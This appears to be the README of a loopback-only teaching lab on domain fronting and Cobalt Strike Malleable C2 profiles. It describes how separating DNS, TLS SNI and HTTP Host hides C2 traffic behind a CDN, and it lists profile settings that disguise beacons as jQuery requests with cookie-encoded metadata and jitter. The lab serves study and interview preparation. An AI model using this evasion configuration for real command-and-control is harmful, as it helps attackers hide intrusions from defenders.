# 域前置 + Malleable C2 Profile 实验台

本地可复现的 C2 隐蔽信道教学靶场，纯 Python 标准库。用真 TLS 握手 + 六组对照，
把「域前置靠什么成立、为什么现在不好用了、CS 上到底配什么文件」变成可打开的证据。

> 授权边界：全程 `127.0.0.1` 回环地址，自签证书只在本实验内使用；
> 不映射公网、不碰任何外部目标、不含可用于真实对抗的免杀或攻击载荷。

## 一、一句话原理

域前置的本质是 **DNS 解析目标、TLS SNI、HTTP Host 三个字段分离**：

- DNS 解析到 CDN 边缘 IP（出站白名单放行）
- TLS SNI 填高信誉域名（证书校验通过，中间设备看到的是正常域名）
- HTTP Host 填真实 C2 域名（CDN 根据 Host 决定回源到哪个源站）

边缘节点解开 TLS 后只看 Host，于是「看起来访问的是 CDN 静态资源，
实际回源到了 C2」。蓝队在看 SNI 和目的 IP 时，看不到 Host 里的真实目标。

两个天然约束，本实验都做了证伪对照：

- SNI 不能直接用 C2 域名：CDN 证书 SAN 不含 C2 域名，客户端校验会挡在 TLS 握手阶段（对照 E）。
- 2018 年后主流 CDN 封堵 SNI≠Host 的请求：域前置随之失效（对照 D）。
  所以本实验验证的是**机制原理**，不是「现在公网还能这么打」。

## 二、目录结构

- `server.py`：CDN 边缘（TLS 终止 + `sni_callback` 捕获真实 SNI + 按 Host 回源 + 封堵开关）与 C2 源站；可命令行单独起服务
- `beacon.py`：手动客户端，指定 SNI / Host / mode 发一条心跳或回传
- `profile.py`：简化 Malleable C2 Profile 解析器、请求构造器、server.output 编码器、jitter 调度
- `profiles/web_js.profile`：一份可打开的 CS Profile 实物，把心跳伪装成 `/jquery-3.3.1.min.js`
- `certs/server.crt` / `server.key`：自签证书，SAN 仅含 `cdn-front.example`
- `run.py`：六组对照实验并落盘证据
- `verify.py`：一键自检，12 项断言
- `练习手册.md`：分关实操、命令、实测输出、报错判读、认知纠错
- `evidence/`：实测 JSON、人读汇总、边缘逐条日志

## 三、启动与验证

```bash
cd /Users/liyuhang/代码库/靶场/domain-fronting-lab
/Users/liyuhang/.local/bin/python3.12 run.py      # 跑六组对照，落盘 evidence/
/Users/liyuhang/.local/bin/python3.12 verify.py   # 核对 12 项断言（读已有证据）
/Users/liyuhang/.local/bin/python3.12 verify.py --rerun   # 重跑并校验可复现性
```

服务端由 `run.py` 在线程内自动起停，不用手动开终端。
端口：`127.0.0.1:9443`（CDN 边缘 TLS）、`127.0.0.1:9101`（C2 源站内网 HTTP）、
`127.0.0.1:9444`（封堵策略对照组）。

**手动逐关练习**（开两个终端，`server.py` + `beacon.py`）：

```bash
# 终端 1：起服务并落盘边缘日志
/Users/liyuhang/.local/bin/python3.12 server.py --edge-log evidence/manual_edge_log.jsonl
# 终端 2：发一条域前置请求，观察 sni 与 host 分离
/Users/liyuhang/.local/bin/python3.12 beacon.py --sni cdn-front.example --host c2.hidden.example --mode profile
```

完整分关步骤、预期输出、报错判读和认知纠错见 **`练习手册.md`**。

## 四、实测结果（seed=42，2026-12-24）

- A 直连 C2：出站白名单只允许连边缘 `9443`，`9101` 被策略阻断
- B 正常访问 CDN：SNI=Host=`cdn-front.example`，200，拿到假 jQuery 注释，无 C2 命令
- C 域前置：DNS/SNI=`cdn-front.example`、Host=`c2.hidden.example`，**200，拿到命令 `whoami`**，POST 回传也是 200
  - 边缘日志同一条记录里实证 `sni=cdn-front.example` 与 `host=c2.hidden.example` 分离，`action=forward_to_c2`，`forwarded_to=127.0.0.1:9101`，响应 `/* d2hvYW1p */`（base64 解码即 `whoami`）
- D 现代 CDN 封堵：开启 `reject_mismatch` 后同款请求 403
- E SNI 用 C2 域名：证书 SAN 不含该域名，`SSLCertVerificationError`，握手阶段失败
- F 流量伪装：教学简化检测器对裸心跳打 150 分（告警），对 Profile 心跳打 35 分（不告警）；
  jitter 1000 次实测 36007~53998 ms，落在理论 36000~54000 ms（45s ±20%）内

## 五、CS Profile 具体配什么

打开 `profiles/web_js.profile`，四个层面的字段：

- 全局：`set sleeptime "45000"`、`set jitter "20"`、`set useragent "Mozilla/5.0 ..."` —— 控制心跳节奏和 UA
- `http-get.set uri "/jquery-3.3.1.min.js"` —— 把心跳路径伪装成静态 JS
- `http-get.client`：三个正常业务头（`Accept` / `Accept-Language` / `Referer`）+ `metadata { base64url; header "Cookie"; }` —— 把心跳元数据编码进 Cookie
- `http-get.server`：`Content-Type: application/javascript` + `output { base64; prepend "/* "; append " */"; print; }` —— 把下发的命令包成 JS 注释
- `http-post`：路径 `/analytics/collect`，`output { base64url; parameter "v"; }` —— 把执行结果编码进表单参数 `v`

这套字段回答的是「如何监听流量伪装、CS 上具体配置什么文件」：
不是改监听器端口，而是用 Malleable C2 Profile 改写每一次心跳的 URI、HTTP 头、body 编码和时间节奏。

## 六、面试口径（绿盟面经第 32~34 题）

- **域前置怎么配置**：先让 DNS 和 TLS SNI 指向高信誉 CDN 域名，保证出站白名单与证书校验都通过；
  再把 HTTP Host 设成真实 C2 域名，靠 CDN 按 Host 回源把流量送到 C2 源站。
  关键是三者分离，不是单纯改个 Host 头。
- **如何监听流量伪装**：用 Malleable C2 Profile 改写心跳特征——URI 伪装成静态资源、
  补齐浏览器 UA 和 Referer、metadata 编码进 Cookie、响应包成 JS 注释、心跳加 sleep/jitter 打散固定周期。
  我做了一个 1000 次采样，45s±20% 的 jitter 实测落在 36~54s 区间。
- **CS 上具体配置什么文件**：`.profile` 文件，核心是 `set useragent` / `set sleeptime` / `set jitter`、
  `http-get` 和 `http-post` 的 `uri`、`client.header`、`metadata`、`server.output`。
- **必须主动补的边界**：2018 年后主流 CDN 拒绝 SNI≠Host，域前置已基本失效；
  我的实验是自己搭的本地边缘节点验证机制，不是实测公网 CDN，更不是真实对抗免杀。

## 七、和已有靶场的关系

`靶场/egress-beacon` 补的是「出网白名单只放行 UDP 53，用 DNS 隧道做 C2」；
本靶场补的是「白名单/SNI 校验放行 CDN 域名时，用域前置 + Profile 伪装做 C2」。
两者分别对应「信道藏在被允许的目的地里」和「身份藏在被允许的域名里」。
